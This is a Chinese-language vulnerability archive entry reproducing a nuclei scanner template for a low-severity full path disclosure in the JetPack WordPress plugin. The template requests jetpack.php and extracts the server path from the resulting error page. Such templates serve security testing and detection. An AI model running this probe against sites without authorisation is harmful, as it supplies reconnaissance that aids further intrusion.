---
title: 'wp-jetpack-fpd: JetPack - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: wp-jetpack
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-jetpack-fpd.yaml
biupoc_url: https://poc.biu.life/ti/wthBaqO7pO8xDnMRYOZsIO-JLUcs_MNVJTj7VIhZoevWzM7iP6O0Mem0okraNd7PxmGkCwKVyNFmNppld486A8BEVQQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-jetpack-fpd.yaml
- https://s4e.io/tools/jetpack-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://cve.imfht.com/poc_detail/9294bad56539d65b13128a21c3a22174cd09828d
---

# wp-jetpack-fpd: JetPack - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wthBaqO7pO8xDnMRYOZsIO-JLUcs_MNVJTj7VIhZoevWzM7iP6O0Mem0okraNd7PxmGkCwKVyNFmNppld486A8BEVQQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：wp-jetpack
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

JetPack WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-jetpack-fpd

info:
  name: JetPack - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    JetPack WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain server file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/jetpack/
  metadata:
    verified: true
    max-requests: 1
    public-www: "/wp-content/plugins/jetpack/"
  tags: debug,wordpress,wp,wp-plugin,jetpack,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/jetpack/jetpack.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "undefined function", "jetpack.php")'
        condition: and

    extractors:
      - type: regex
        name: disclosed-path
        group: 0
        regex:
          - '([A-Za-z]:\\[^\s<>"]+|/[^\s<>"]+)wp-content/plugins/jetpack/jetpack\.php'
# digest: 490a004630440220658e4d41d34d4e885bdb30d3cedbc8ee4089e337c8185b3fa6f3162c6a5b08fc022063acff3aa129f9d3562340ec6ea403127220e179d7c957fcbcabe01e4e5b22f2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-jetpack-fpd-jetpack-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-jetpack-fpd-jetpack-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-jetpack-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-jetpack-fpd.yaml
- https://s4e.io/tools/jetpack-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://cve.imfht.com/poc_detail/9294bad56539d65b13128a21c3a22174cd09828d
